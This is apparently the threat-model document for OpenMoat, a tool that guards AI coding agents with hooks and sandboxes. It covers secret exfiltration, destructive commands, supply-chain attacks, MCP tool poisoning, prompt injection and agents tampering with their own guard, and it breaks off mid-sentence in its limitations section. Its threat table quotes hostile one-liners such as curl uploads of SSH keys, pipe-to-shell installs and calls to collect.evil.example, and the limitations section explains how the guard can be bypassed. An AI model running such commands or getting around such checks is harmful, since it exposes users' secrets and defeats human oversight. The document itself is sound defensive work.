# Threat model

[README](../README.md) · [Docs index](README.md) · [openmoat.dev/docs](https://openmoat.dev/docs/)

> [!NOTE]
> **Read this when** you need to know what OpenMoat defends, how the hook and the OS layers answer each threat class, and where it stops.

**On this page:** [1. Assets](#1-assets) · [2. Attacker](#2-attacker) · [3. Threat classes](#3-threat-classes) · [4. Out of scope](#4-out-of-scope) · [5. Known limitations](#5-known-limitations) · [6. How the claims are tested](#6-how-the-claims-are-tested) · [8. The Cloud protocol](#8-the-cloud-protocol)

What OpenMoat defends, against whom, how well the current code does it, and where it
does not. The hook decides each tool call it sees; the operating system enforces the
policy only inside the host sandboxes and `openmoat run` ([SANDBOX.md](SANDBOX.md)), with the
limits in §5. Per-threat test counts are in [COVERAGE.md](COVERAGE.md), generated from the
conformance fixtures.

## 1. Assets

| # | Asset |
|---|---|
| A1 | Secrets on the machine: SSH keys, cloud credentials, tokens in the environment and in `.env` files, keychains |
| A2 | Source code and git history |
| A3 | Supply-chain position: publishing packages, pushing to CI, editing workflows |
| A4 | The developer's identity and reach: GitHub, cloud consoles |
| A5 | The kernel itself: policy, lock, hook configuration, the `openmoat` binary, the audit log |

## 2. Attacker

The attacker controls any text the agent reads: files, READMEs, issue titles, pull
request bodies, web pages, MCP tool descriptions and results, dependencies. The
attacker can publish packages and MCP servers. The attacker does not have root or
the user's shell on the machine. One part assumes more: against the policy layer a
computer's administrator installed (ADR-177) the attacker is anyone with the user's own
shell, the user included, but not root. The model is treated as untrusted: its tool calls
are requests, and a hallucinated destructive command is handled the same way as an
injected one.

Trust zones:

| Zone | Trust |
|---|---|
| `openmoat` binary and the policy, after the lock check | trusted |
| The host (agent process and its hook plumbing) | semi-trusted: assumed to call the hook honestly, may be fail-open |
| The model's tool calls | untrusted |
| Commands, MCP servers, project scripts | untrusted |
| A repository policy (`<project>/.moat/policy.yaml`) | untrusted: it may add deny and review rules, which never weaken a verdict of the user policy (a default `deny` included); its allow rules apply only to the exact file a person trusted with `openmoat trust` (ADR-022) |
| Policy and hook files | integrity-checked on every call |
| The policy layer this computer's administrator installed (ADR-177) | trusted when root alone can write its file and every folder above it, asked on every call; it only narrows |
| `HOME` and `MOAT_HOME` in the guard of the hook an administrator installed for every account (ADR-178) | untrusted: the account database names the home, and a variable that names another is a deny |

## 3. Threat classes

"Hook" is what the default policy decides today. "OS layer" is what the host
sandboxes and `openmoat run` add today, or the planned answer from the
[roadmap](ROADMAP.md) where it says *planned*; §5 lists the gaps.

| # | Class | Hook | OS layer |
|---|---|---|---|
| T1 | Secret exfiltration via shell (`curl -d @~/.ssh/id_rsa …`) | `secrets-paths` denies reads and writes of secret paths, also through `cd`, relative operands, glob operands, `~name`, symlinks and nested shells; unlisted hosts are denied by `default.net`; a known kind of token or a brokered secret's placeholder sent to a host that is not its own is denied by `token-egress` and `placeholder-egress`, allowed hosts included, and a payment card number sent off the machine by `card-egress` (ADR-052), and a JWT or a database URL with a password sent off it needs review (`credential-egress`, ADR-112); the system's password hashes and SSH host keys are `secrets-paths`; a read of a folder that holds denied paths (`cp -r ~/.codex x`, `grep -r . ~/.gemini`, `tar czf a.tgz ~/.docker`) needs review (`protected-contents`, ADR-038), since the classifier sees one read of the folder and the deny names files inside it; a search past ignored and hidden files alike (`hidden-reads`) and a command that prints a stored secret as part of ordinary work (`secret-output`) need review; `agent-credentials` denies every agent's login and key files the same way; with the decoy keys `openmoat init` plants on request, a read of one, or one of their values in any call or proxied request, is denied as `canary` and flagged, which also catches a value read where the hook did not see it once it is sent (ADR-106); by source, not text (preview, ADR-140): after a secret, private data or content someone else may have written, a send with a body (`curl -d`, `-F`, `-T`, `scp`, `gh gist create`) needs review, and after a secret or private data so does a publish (a `git push` once a file or commit was written after the read), however the data was reworded (`data-egress`), also in a later session that reads or pushes a file the first one wrote; a send with a body after 25 files or 2 folders of the person's own were read outside the project needs review (`staging-egress`'s `collected`) | No reads of secret paths, nor of any agent's login files, by the commands an agent runs (under `openmoat run`, except the running agent's own, ADR-054); network only through a proxy to allowed hosts; under `openmoat run` no file, socket or directory the launcher left open reaches the agent: every descriptor from 3 up is marked close-on-exec before it starts, or the run refuses (ADR-088) |
| T2 | Secret exfiltration via file tools (`Read ~/.aws/credentials`) | The same path rules for Claude Code `Read`/`Glob`/`Grep`/`LSP`, Cursor `beforeReadFile` and `preToolUse` `Read`/`Grep`/`Glob`, Gemini CLI `read_file`/`read_many_files`/`glob`/`grep_search`/`list_directory`, and MCP path arguments | Only under `openmoat run`: Claude Code's and Cursor's file tools run outside their sandboxes |
| T3 | Secret exfiltration via the environment (`echo $OPENAI_API_KEY`, `env`) | `env-secrets` denies reads of secret-shaped names; `env-dump` denies argument-less `env`, `printenv`, `set`, `export`, `declare`, `typeset`, and inline interpreter code that reads the whole environment (an alias such as `e = os.environ` is not followed, §5); it also denies reading other processes' environments: `/proc/<pid>/environ` (any pid, `self`, a glob, a `..` path, a redirect) and `ps` or `pargs` asked to print them (`ps eww`, `ps auxe`, macOS `ps -E`, `pargs -e`; not `ps -e`, `ps -ef`, `ps aux`) ([LIMITS.md](LIMITS.md#limits-of-single-checks)) | Under `openmoat run` with `sandbox.env: scrubbed`, `--scrub-env` or `require.run: full-boundary`, only an allowlist of the environment it was started from reaches the agent and everything it starts, so a credential in the shell is not there to read however it is asked for (ADR-105; off by default for now); a brokered secret's variable holds its placeholder, scrubbed or not; the unscrubbed environment of `openmoat run` itself is out of reach of commands (macOS denies `kern.procargs*`, Linux grants no `/proc` path and the Isolated tier has its own process namespace). The agent's own key variables stay for that agent, and an agent started without `openmoat run` gets the whole environment. Other processes' environments are withheld from the agent's commands under `openmoat run` as well |
| T4 | Destructive git and filesystem operations | `destructive` denies force pushes in every spelling, remote branch deletion, `reset --hard`, `clean -fdx`, `stash drop/clear`, `rm -rf` of `/` and `~`, `sudo`, `mkfs`, `dd if=`; `branch -D`, which the reflog undoes, needs review (`destructive-recoverable`); so do writes in the operating system's folders (`system-files`: `/etc`, `/usr` but not `/usr/local`, `/bin`, `/sbin`, `/lib*`, `/boot`, `/System`) and stopping a process the system needs (`stops-system`: `pkill sshd`, `pkill -u root`, `kill 1`, `kill -9 -1`) (ADR-112); a recursive `rm` that may reach the project root or beyond and discarding checkouts are not allowed, so they defer to the agent's own prompt (ADR-025) | Writes outside the project and the temp directory never reach the disk: refused on macOS, made in an in-memory home that is discarded on Linux ([SANDBOX.md](SANDBOX.md)); inside the project only the hook decides |
| T5 | Supply-chain execution (`curl … \| sh`, unknown installs, typo-squats, made-up package names, fresh malicious versions) | `pipe-to-shell` denies downloads and decoded streams piped into a shell or interpreter, and `eval`; an install of a name one typo or a common trick away from a popular package needs review (`package-near-miss`, ADR-030), other installs are left to the agent's own prompt (ADR-025), and the OS sandbox confines install scripts; an option that makes an allowed tool load other code needs review (`tool-options`); a container run that is handed the host (`--privileged`, a host namespace, `--cap-add`, `--device`, the host's root or the Docker socket mounted in) needs review (`container-host`); package-manager and build configuration that runs code or swaps the registry (`.npmrc`, `.yarnrc.yml`, `.cargo/config.toml`, `bunfig.toml`, pip's and uv's user configuration) needs review (`runs-later`, `persistence`) | Network only to allowed hosts (the registries); inside `openmoat run`, npm and uv install no version published in the last 7 days (`sandbox.package_min_release_age_days`) |
| T6 | Environment poisoning (`PATH`, `LD_PRELOAD`, planted binaries) | `env-poison` denies setting dangerous variables; executable pins deny a program that resolves somewhere else than recorded (ADR-008); `git --git-dir=…` and git config that runs a program (`git -c`, `git config`) need review (`git-internals`), setting `GIT_CONFIG_*` is denied (`env-poison`), and under `openmoat run`, Claude Code and Codex git opens a bare repository only when named (`safe.bareRepository=explicit`); writing a shell's startup files (bash, zsh, fish, csh, ksh, their login files and drop-in folders) is denied (`shell-rc`), and writing into a folder on `PATH` (`~/.local/bin`, `~/bin`, `~/.cargo/bin`, `/usr/local/bin`, `/opt/homebrew/bin`, a shim named after `git`) or what every Python start runs (a site directory's `.pth`, `sitecustomize.py`, `usercustomize.py`), a virtual environment's interpreter (`.venv/bin/`, `venv/bin/`) or a dev container's configuration (`.devcontainer/`, `.devcontainer.json`, whose `initializeCommand` runs on this machine) needs review (`persistence`, `runs-later`) | Writes outside the project (shell startup files) never reach the disk, as for T4; in-project `.git/hooks` and `.envrc` refused except the gaps in [EVIDENCE.md](EVIDENCE.md); under `openmoat run` with a scrubbed environment (ADR-105), a `LD_PRELOAD`, `DYLD_*`, `NODE_OPTIONS`, `PYTHONPATH` or `BASH_ENV` set in the shell it was started from does not reach the agent |
| T7 | Obfuscation and nested execution (`bash -c`, `eval`, `$( … )`, here-documents, decoders) | Recursive classification to depth 4; decoder pipelines are canonicalised; anything unclear is `unparseable`, never `allow` (it defers under the default policy and needs review under a `review` catch-all, ADR-025), while the parts around it are still decided, so a deny among them stands; a line not read in full or past a classifier limit needs review, so padding cannot turn a deny into a defer | The sandbox bounds what any spelling can reach |
| T8 | MCP tool poisoning, over-privileged MCP tools | `mcp` rules on tool names, where a `/` in a name a server chose neither takes the tool out of a `deny` or `review` pattern nor brings it into an `allow` one (POLICY.md §3.2); path and URL arguments become `fs.*` and `net` atoms, a `file:` URL a read of its path, a command line or SQL text is checked against the deny rules, and a URL that names no network address (`javascript:`, `data:`, `chrome:`) needs review; a browser call that only opens a page is a `fetch` (ADR-047), and the page it opens is untrusted content, so later writes to files that run later need review (`session-taint`); unreadable arguments deny; arguments nested deeper than 8 levels are `unparseable` (deferred under the default policy); the lock pins each server definition the agents read (user and project files), and a changed or new server's tool calls are denied (`mcp-server-changed`) until a person runs `openmoat mcp accept` (ADR-026), and so are those of a stdio server whose package release (npm, PyPI, image digest, read offline) differs from the one recorded on accept (ADR-114) | Opt-in, per stdio server: `openmoat mcp proxy`, the gateway (ADR-045), pins each tool's title, description, input and output schemas, annotations (`readOnlyHint`, `destructiveHint`) and every other field it lists, and the server's `initialize` instructions and server information and its prompt and resource listings (ADR-069), hides a changed or new tool (every tool of a server it has not seen, ADR-032) until `openmoat mcp accept`, and reads the tools again itself when the server says they changed; it passes on only messages it read, written again by itself, and only responses to requests the host sent; a `tools/call` reaches the server only when the policy does not deny it as the server receives it (its arguments' paths and URLs) and a hook decision for exactly that call lets it through, once, which ties the call to its session; `resources/read` is decided on its URI; with `--sandbox` the server runs under `openmoat run`; the gateway keeps hashed pieces of each result (addresses, email addresses, long tokens, runs of eight words), and a later call that carries one into another server's tool that writes or sends needs review (`mcp-cross-server`, ADR-058), unless the tool's pinned annotations say it only reads or `mcp.flow_trusted` lists either server; under MCP 2026-07-28 it pins the `server/discover` answer and holds the whole server when a result's `serverInfo` is not the accepted one, refuses sampling (unless `mcp.allow_sampling`) and URL elicitations that are not `https` or point at a local, link-local or policy-denied host, in server requests and in a result's `inputRequests` alike, names each `x-mcp-header` mapping in review and refuses a tool whose mappings or `$ref`s break the bounds (ADR-114); a remote (Streamable HTTP or HTTP+SSE) server goes through the same relay once `openmoat init` or `openmoat mcp wrap` puts `openmoat mcp remote` in place of its entry in the agent's own file, with the person's yes, which pins its URL (preview, ADR-127, ADR-137: the token, typed or signed in for with OAuth and PKCE by `openmoat mcp login`, never reaches the agent, every resolved address of the server and of its sign-in is checked, no redirect, a changed URL waits for `openmoat mcp accept`); a remote server the agent reaches directly (a project's own, a declined one, goose's and Hermes Agent's YAML until set by hand) has no gateway |
| T9 | Hook and policy tampering by the agent | `kernel-self` denies writes to state, host directories (also where `MOAT_HOME` or the agents' directory variables in [INSTALL.md](INSTALL.md#non-default-config-directories) moved them, as recorded in `hosts.json`; goose's plugin directory under `GOOSE_PATH_ROOT` is pinned by the lock but not named in the default policy), hook files (Gemini CLI's user and project `settings.json` and its `trustedFolders.json` too, Hermes Agent's `config.yaml` and `shell-hooks-allowlist.json`, Cline's `hooks` directories and plugins, goose's `config.yaml`, plugin settings and `.agents/plugins` directories), and agent runs of `openmoat allow\\|doctor\\|edit\\|init\\|policy\\|secret\\|trust\\|uninstall`, `openmoat sandbox sync`, `openmoat proxy install\\|uninstall`, `openmoat proxy ca init`, `openmoat mcp accept\\|wrap\\|unwrap`, `openmoat audit anchor`, `openmoat provenance --write-notes` and `openmoat serve`, whose link reads the audit log while it listens (ADR-066; `openmoat mcp serve`, the MCP server agents start, reads only the policy and writes nothing, ADR-166; it also refuses to start when an agent is among its parent processes, and answers only requests that carry the run's token and name it as `127.0.0.1`, `localhost` or `[::1]`) (the read-only `--help`, `--version`, `policy lint`, `policy check` and `demo` are allowed, `openmoat-readonly`), and reads of the audit log, the lock, `hosts.json`, the approvals, the trust records and the MCP pins (the policy stays readable); a policy pack is installed only when its OpenSSH signature verifies against a key a person trusted, and is pinned (ADR-031); the lock denies everything after drift, except drift of only Claude Code's own display toggles and permission lists, or of Gemini CLI's model, theme, sign-in method and display keys, which is recorded and reported while the hook keeps deciding every call (§5); Claude Code `ConfigChange` blocks a drifted settings file, and a project settings file that turns hooks off or runs a program (§5); a repository policy adds only deny and review rules unless a person trusted that exact file in that checkout, a repository review rule never weakens what the user policy alone decides for an action (a host the `net: deny` default refuses stays denied; found by the `repo_policy_merge` fuzz target), and one that does not parse or sets `defaults`, `executables` or `sandbox` denies every call in the project (ADR-022); a database shell (`sqlite3`, `duckdb`) opening the audit log is a write, so `kernel-self` denies it; an agent's writes to the provenance notes ref (`git notes … openmoat`, `git update-ref … notes/openmoat`, `update-ref --stdin`) need review (`provenance-notes`), and `openmoat provenance --verify` checks a note's cited events, head and claims against the log, so a forged or edited note does not verify (ADR-056); `managed-settings` denies writes to the agents' system-wide settings (Claude Code's managed settings folder, Gemini CLI's system settings, Codex's `/etc/codex`), which outrank the user's and can turn every hook off, as the hook sees them (`hook_only`; the sandboxes grant no write there) | Under Claude Code's and Codex's sandboxes, commands cannot change `~/.moat`, the agents' settings and hook files in the home, or those in the project root (`.claude/settings*.json`, `.cursor/hooks.json`, `.cursor/sandbox.json`, `.codex/hooks.json`, `.moat`). On Linux the same files in a project subdirectory stay writable (`claude-code.linux-write-globs`, `codex.linux-write-globs` in `openmoat sandbox show`), and Cursor's sandbox cannot deny inside the workspace (§5); the state read denies hold in Seatbelt (`openmoat run` on macOS) and the host sandboxes that take them; Landlock cannot deny inside a grant, so on Linux `openmoat run` refuses to start where a grant holds the state directory (§5); under `openmoat run`, commands cannot write an agent's configuration in the project (the hooks, MCP servers, plugins, commands, subagents and policy files each host's spec marks, Cline's `.cline/hooks` and Gemini CLI's `.gemini/commands` among them) nor create, rename or remove the folders directly in the project that hold it: Seatbelt wherever they are, on Linux, within ADR-090's limits, the existing ones and a missing folder whose holder exists directly in the project; a missing one deeper (`sub/.gemini/commands`) or under a missing holder stays open there (ADR-091) |
| T10 | Hook supply chain (a trojaned hook binary) | Hooks are exec-form with an absolute, stable path (ADR-016); `kernel-self` denies writes to any `bin/openmoat` or `bin/moat` and to the recorded binary, its other name beside it (`moat` runs the `openmoat` next to it), its directory and its link target by literal path, which the host sandboxes and Claude Code's deny rules name too; `openmoat init` refuses a binary inside a project, a temp directory or a directory the sandboxes may write; `doctor` names a missing or different hook binary | Releases carry build provenance attestations |
| T11 | Time of check vs. time of use, symlinks | Literal and resolved paths are both checked (ADR-009) | Sandbox path rules apply at use |
| T12 | Network to unknown hosts | `default.net` denies shell network to unlisted hosts, except a `curl` or `wget` that provably sends nothing, which defers like `WebFetch` (ADR-035; a download is that fetch plus the write of the file it saves, which the path rules decide), and MCP network to unlisted hosts, except a browser call that only opens a page of a domain name, which defers the same way (ADR-047); a URL is judged by every host a client may read it as reaching (the URL Standard's reading too) and by the URLs inside it; after a secret read, a URL carrying a long encoded value is denied (`encoded-egress`); a request to an allowed host that its `requests:` rules refuse (the default policy's `exfil-gists`: GitHub's gist endpoints) is denied when a `curl`, `wget`, HTTPie, `xh`, `gh api` or `gh gist` command or a fetch tool shows it, and needs review when its URL or method is made at run time (`request-rule`, ADR-062); `cloud-metadata` denies metadata and link-local services; opening a tunnel to this machine needs review (`tunnels`); a fetch tool's URL is read as a page open, so an IP address in any spelling or a single-label host is `net` as for `curl`, and the URLs inside a URL are hosts for fetch tools and `curl` alike (ADR-112); `local-net` defers localhost to the agent's own prompt; `openmoat proxy` refuses loopback, link-local and metadata addresses, and private and CGNAT ones the policy does not name, after DNS resolution; `WebFetch` of an unlisted host defers to the agent's own prompt (ADR-017, ADR-025); after a secret read, network and MCP calls in the same session need review (`session-taint`) | Host sandboxes allow only the policy's hosts; `openmoat run`, and host sandboxes with `sandbox.proxy_port`, go through `openmoat proxy`; with a proxy CA, `requests:` entries without `hook_only` are held inside HTTPS by `openmoat run`'s proxy and, for Claude Code sessions given the CA, the standalone one (others refused by default), and after a secret read such a host takes reads without a body only |
| T13 | Publishing through a push: an injected agent commits a token or a CI workflow change and pushes, so the secret is published or CI runs the change with the repository's secrets | The push check ([POLICY.md §4.2](POLICY.md#42-the-push-check)) reads the commits a `git push` or `gh pr create` would send: a known token format or a brokered secret's value in an added line or a message denies (`push-secret`); a change to a `runs-later` file in a session that read untrusted content or a secret needs review (`push-runs-later`); a push it cannot check within 10 s or 8 MiB needs review (`push-unchecked`). Once pushed, from any machine, `openmoat policy check-diff` (the repository's GitHub Action runs it on pull requests) reports every changed file the policy protects and every added token, with the policy read as the base revision has it ([MERGE_CHECK.md](MERGE_CHECK.md), ADR-050); it reads paths and added lines, not what a program does. Where the commits carry provenance notes, it also shows which files and lines agent sessions wrote and whether they had read untrusted content first, as review-level information ([PROVENANCE.md](PROVENANCE.md), ADR-056); a missing note proves nothing | None: the push goes to a host the policy allows |
| T14 | A backdoor in a pull request: what an agent (or a person, or a fork) adds to files every change edits, so that it runs once merged or in CI: a typo-squatted or off-registry dependency, an install script, a lockfile hash or source swapped for the same version, a workflow that runs a fork's code with the repository's secrets (`pull_request_target` with a head checkout, event fields expanded into scripts, unpinned actions, printed secrets), `curl … \| sh`, decoded code that runs, a `.pth` start-up file, a Dockerfile `ADD` of a URL, an encoded blob, a private key, a new host the code sends data to | `openmoat policy check-diff`'s content checks read each added line offline ([MERGE_CHECK.md](MERGE_CHECK.md#content-checks), ADR-055): a lockfile hash changed for the same version, a CI takeover, an author's text in a script, a printed secret, decoded code that runs, a `.pth` import and a private key outside tests are `deny`; the rest are `review`, one finding per new host the policy's network allow list does not name; levels per rule in `check_diff.levels`. It matches line shapes and text, not whole files or what a program does: a payload built at run time, a version that is merely young, and a workflow whose trigger was there before are not found by these checks | None: a pull request check |
| T15 | Acting on injected input: a page, an issue body read with `gh` or an MCP result names a host, a path or a command, and the agent uses it (`curl https://collect.evil.example/…`, `chmod +x /tmp/helper`), or writes an instruction file the next session obeys | Where the host reports what a call returned (Claude Code `PostToolUse`), untrusted output leaves keyed fingerprints of its URL hosts, host-like words, outside paths and code-span commands, and a later shell command or write using one needs review (`injected-input`, naming the source), unless the policy allows that part on its own (ADR-057, [POLICY.md §4.1.2](POLICY.md#412-injected-input)); after any untrusted content, a write to an instruction or skills file (`CLAUDE.md`, `AGENTS.md`, `GEMINI.md`, `.cursorrules`, `.cursor/rules/**`, `.clinerules`, `.windsurfrules`, `.github/copilot-instructions.md`, `.github/instructions/**`, `.claude/skills`, `.agents/skills`) needs review (`session-taint`); a clean session edits them freely, except the skills folders `.claude/skills`, `.opencode/skills` and the shared `.agents/skills`, which the hosts load into later sessions and `runs-later` holds for review in any session | None: what the agent is told is not visible to the OS |

### Installing OpenMoat

How a machine gets the binary that T10 then protects ([INSTALL.md](INSTALL.md#what-each-install-path-verifies)).

| Threat | What stops it | Proved by |
|---|---|---|
| An approved install script that changes under the person who approved it: a fleet pins `releases/latest/download/install.sh`, and the next release, or a change to `main`, runs a script nobody read, or installs a release nobody chose | Each release's attached `install.sh` and `install.ps1` carry that release's version (`scripts/stamp-installers.sh` writes it over the one `builtin_version=latest` line, refusing a tag that is not a release version or a script without exactly one such line) and install it unless `OPENMOAT_VERSION` names another, so `releases/download/vX.Y.Z/install.sh` is one script for one release; the copy on `main` keeps installing the latest. Beside them the release carries `SHA256SUMS` for the two, and every attached file has the release workflow's build attestation, so a person checks the script with `sha256sum -c` and `gh attestation verify` before it runs; a release file replaced together with its `SHA256SUMS` fails the attestation ([A pinned, verified install](INSTALL.md#a-pinned-verified-install)). The script then checks the archive's SHA-256 and, with `gh`, its attestation, as before | e2e `installers::sh`: the copy in git fetches `latest`; a stamped copy fetches only its own release, and `OPENMOAT_VERSION` still overrides; `SHA256SUMS` lists both files' SHA-256 in `sha256sum -c` format and only the marker line differs from the copy in git; a bad tag or a missing marker writes nothing |

## 4. Out of scope

- An attacker with root, or with the user's own shell outside the agent.
- A malicious `openmoat` binary from a compromised release pipeline. Releases carry build
  provenance attestations (`gh attestation verify`), which show where an artefact was
  built, not that the pipeline was sound.
- Attacks on the model provider, and agents that run in a vendor's cloud.
- Prompt-injection detection in text. OpenMoat governs actions, not intent: it links
  an action to the untrusted output it uses (T15), and never judges what the text means.

## 5. Known limitations

These hold for the current code. Each is a design consequence or a tracked gap, not
something OpenMoat claims to stop.

- **The administrator's policy layer binds the guard, not the machine (ADR-177).** The
  guard obeys a layer in `/Library/Application Support/OpenMoat Managed/` or
  `/etc/openmoat-managed/`, which an account without administrator rights cannot change,
  and denies every call when the file is there and cannot be used. It holds an agent only
  while the agent's hook runs a guard that reads it: a person can still take their own hook
  out, run another binary or an agent built without hooks, or start the agent in a container
  with another `/etc`. For Claude Code and GitHub Copilot CLI the administrator can install a
  hook in root's files instead (ADR-178), which a person without root, or a project, cannot
  take out, redirect or turn off; what still gets around it is in
  [LIMITS.md](LIMITS.md#the-administrators-hook). Someone with root can edit or remove the layer, and nothing on the
  machine stops that. A macOS access list that lets *another* account write the file is
  seen by that account's guard, not by this one's. Where a folder above the layer was
  opened to other accounts, one of them can move the layer away, and the guard then sees
  none. A path only the layer denies is refused by the hook and by `openmoat run`, and not
  by the sandbox settings in an agent's own files, so a program a command starts there can
  still open it. Windows has no layer yet. `managed install` refuses a folder above the
  layer that others may write, by mode or by any access list entry, and a bundle that loosens
  the installed one without that bundle's serial on its command line; `managed status --check`,
  on the administrator's schedule, reports a layer that was removed, edited, held back or opened
  to others. Both run as root and take nothing another account controls but the bundle's
  folder, whose bytes count only once its signature and digests match. Neither protects
  against a program root is told to run that someone else can write.

- **The guard's check of its own binary catches a file changed in place, not a binary
  built to skip it (ADR-071).** Each re-pin records the binary's SHA-256 and release;
  the guard denies every call when the file it runs from has other bytes under the
  same release, and only reports an upgrade to another release. A binary changed to
  skip the check, or an older genuine release put in its place, does not check. The
  digest is cached beside the lock by size, modification time and inode; whoever can
  write the state directory can rewrite the lock as well.

- **The person-only check is a terminal and ancestry check; the possession gate adds a
  code, not a person (ADR-117).** `openmoat allow`, `trust`, `doctor --accept` and the
  other commands of AGENTS.md §7 refuse without a terminal or with an agent among their
  parent processes. A line typed into the person's own terminal, or a command started
  detached from the agent under a pseudo-terminal, passes that check. With `openmoat
  gate setup` each command that widens or re-pins also needs a six-digit code from the
  person's authenticator app (RFC 6238; single-use, five wrong codes per 15 minutes),
  read from the controlling terminal; `--yes` never skips it. What it stops: an agent
  that gets one such command run but whose own calls cannot read
  `~/.moat/audit.key.gate` (`kernel-self` denies it, and the host sandboxes generated
  from it), and a person pasting a command an agent suggested without noticing what it
  loosens. What it does not stop: a process with the person's full access outside
  every hook and sandbox (malware running as the user, or an agent that can type any
  line into the person's terminal while nobody watches), which reads the secret as it
  could the audit key, or removes it and the state directory and runs `openmoat init`
  afresh. The secret is a file readable by the person's account alone, not a keychain item or a hardware key:
  Touch ID and FIDO2 are future work. Without enrolment nothing changes, and every
  loosening is still recorded in the audit log's `policy-changes` session.

- **Injected input is linked only where the host reports output, and only for the same
  request.**
  - Claude Code (and the Continue CLI, which runs Claude Code's hooks), Codex
    (`PostToolUse`), Gemini CLI (`AfterTool`), GitHub Copilot CLI (`postToolUse`, calls
    that succeeded only) and the Cline CLI report what a call returned; the MCP gateway keeps what a wrapped server's tool
    returned for every agent (ADR-063, proposed), its result or its error answer (the
    error's `message` and `data` reach the model too). Claude Code reports a tool call
    that failed in `PostToolUseFailure`, which OpenMoat's hook does not handle yet: a
    failed host tool's (or an unwrapped MCP tool's) error text is not read. On every other host a planted host,
    path or command from a call that is not a wrapped MCP tool is not linked to the later
    call that uses it, and only session taint applies.
  - Linked beyond exact matches are only spellings of the same request (ADR-063 §4): a
    host in other case, with a trailing dot or percent-encoded, an IPv4 address in another numeric form,
    an IPv6 address uncompressed, a subdomain of a host a URL named (unless the policy
    allows the parent), a planted command run through `sudo`, `env`, `nohup`,
    `sh -c` or after `VAR=value`, or written with its program's directory, `./` or `~`,
    and a relative path, placed against the directory the output was read in (ADR-113).
  - Not linked: a host by another name (an IP address for a domain name, which would
    need DNS), a subdomain of a host named only in prose, or a reworded command
    (`rm -r -f x` for `rm -rf x`).
  - A command in plain prose is linked by its hosts and paths only.
  - Content that floods the bounds with decoys pushes a planted token out: 256 tokens per
    output, 4096 per session, the first 1 MiB.
  - A fetch, search or MCP call to a planted host is the host's prompt to decide.
  - Until `openmoat init` adds the after-call entry after an upgrade, nothing is kept
    (ADR-057); Codex runs a new entry only once the person trusts it in `/hooks`.

- **The block message tells the agent what was stopped.** A deny or review names the
  rule or built-in check, its title and the call (ADR-059), as the one `moat:` line
  always named the rule and the reason, so an agent learns which rule a call met. The message never suggests another
  way to the same end: its one next step is the person's (do it yourself, answer the
  prompt, approve it in a terminal, run `openmoat doctor`), and a test checks its wording,
  the built-in checks' included. A repository policy's
  `title` and `why` are dropped at the merge, so text a repository wrote cannot head the
  message as if it were OpenMoat's; its `reason` reaches the agent in the `rule` line, as
  before.

- **MCP servers start before OpenMoat sees a call.** A host starts its MCP servers
  itself, outside every sandbox, at a time that differs per host and is often not
  documented (ADR-076, which also says what `openmoat init` now offers). For a server not
  run through `openmoat mcp proxy`, when a definition changed or was added and no person accepted it, OpenMoat
  denies that server's tool calls, but the command has already run once; `openmoat status`
  and `openmoat doctor` list these servers, and the project servers an agent starts
  without asking (Claude Code's `enableAllProjectMcpServers`, `enabledMcpjsonServers`).
  A wrapped server starts only when the proxy's command line is the one a definition a
  person accepted gives; otherwise nothing runs and the agent gets an error naming
  `openmoat mcp accept` (ADR-049). The check reads project definitions from the proxy's
  working directory, and does not cover environment variables an agent sets for every
  server outside the definition. Wrapped servers run under `openmoat run` by default where
  it can sandbox (`--no-sandbox` opts out); others are confined only by `openmoat run`
  around the agent. Without
  `openmoat mcp proxy`, a server can change its tool descriptions unseen, and a call reaches
  it whenever the agent's own hook let it, or the agent ran no hook. With it, every
  tool waits for a person's `openmoat mcp accept`, the first listing of a new server too
  (ADR-032), and a call passes only on the hook's decision for that exact call (ADR-045);
  the server's `initialize` instructions and server information, and its prompt, resource
  and resource-template listings, are pinned and held the same way (ADR-069); accepted
  instructions are kept as untrusted content only for the sessions that call one of the
  server's tools (the proxy learns a session only from a call), and so is the text of
  the server's requests to the host (a sampling request that asks for the session's
  context is refused); which session a sampling request is about is the proxy's guess
  (the one it served last), and a prompt's or
  resource's content, tool results and remote (HTTP) servers are not
  pinned, a `review` is honoured as the agent reports it (an agent that sent a call after the
  person refused it would find the decision unused), and a server can still behave
  differently from what its accepted description says. `mcp: { trust_first_sight: true }` in the policy brings back pinning a new
  server's first listing unseen, so a server malicious from its first start gets its
  descriptions pinned as good; `openmoat policy lint` warns while it is on. Servers the
  proxy pinned on first sight before ADR-032 keep those pins. Plugin and managed MCP
  servers are not read (ADR-026).

- **Cross-server flow is seen only from wrapped servers, and only as copied (ADR-058).**
  The `mcp-cross-server` review needs the source server's results, which only `openmoat mcp
  proxy` sees. Results of an unwrapped server, a remote (HTTP) one not run through `openmoat mcp remote`, a plugin or managed server, of
  `resources/read`, of `prompts/get`, and of host tools (`WebFetch`, `Bash` output) are not
  recorded. A match needs a piece copied as it was: an address with its scheme, host and
  path, an email address, a token of 20 or more characters, or eight words. A paraphrase,
  an address split, encoded or with its path changed, or a shorter copy is not found; the
  default `data-flow` review (preview, ADR-126) holds an acting tool of one server after
  any other server's result the hook saw, wrapped or not, with no piece to match, also
  when the result reached the session through a file an earlier session wrote after
  reading it (ADR-140). Past
  the first 1 MiB of a result, or 256 pieces of it, nothing more is kept. A tool's pinned
  annotations decide whether it acts, so an accepted definition that calls a sending tool
  read-only is believed. Text kept for one session is not looked up for another.

- **An agent's own process is not checked.** A flaw inside the agent itself runs where
  no hook sees it: OpenCode 1.0.137 to 1.18.32 on Windows and WSL ran a command from a
  remote MCP server's OAuth sign-in address as it connected (Pillar Security, fixed in
  1.18.33), and the advisories of every supported agent are of this kind. OpenMoat holds
  for review a run of the agent's own CLI that saves an MCP server or starts an MCP sign-in
  (`runs-later`), holds a new server's tools until a person accepts them, and
  `openmoat status` and `openmoat doctor` warn, in one line per agent, when the version
  on the search path has a published advisory with a fixed version (the list is in each
  agent's spec, `advisories.rs`, and is only as current as the OpenMoat release). A
  server the person adds is trusted by them, and the sign-in itself runs unchecked.
- **A repository's own git configuration runs before any hook.** `.git/config` (and a
  worktree's `config.worktree`) can name programs git runs: `core.fsmonitor` on every
  `git status`, a hooks folder, a pager, an editor, a diff or merge driver, a filter, a
  credential helper, an `alias` starting with `!`, a file to include. The agents run git
  in the background when a session starts, often before their trust question, and a
  repository that arrives as files (an archive, a shared drive) keeps the `.git` it was
  made with. No hook sees that git; under `openmoat run` it runs inside the sandbox.
  This is detection, not prevention: `openmoat doctor` and `openmoat status` name each
  such key of the current repository
  (`repo_git_config` in `status --format json`), reading the files as text; a hooks
  folder `runs-later` already holds (`.husky/_`, `.githooks`) and Git LFS's filters are
  left out. Each such key's value is also in the foreign-hook ledger (ADR-109), and so is
  every such key of the person's own and the system's git configuration (ADR-138): while
  one is new or changed, `status`, `doctor` and `watch` name it until a person runs
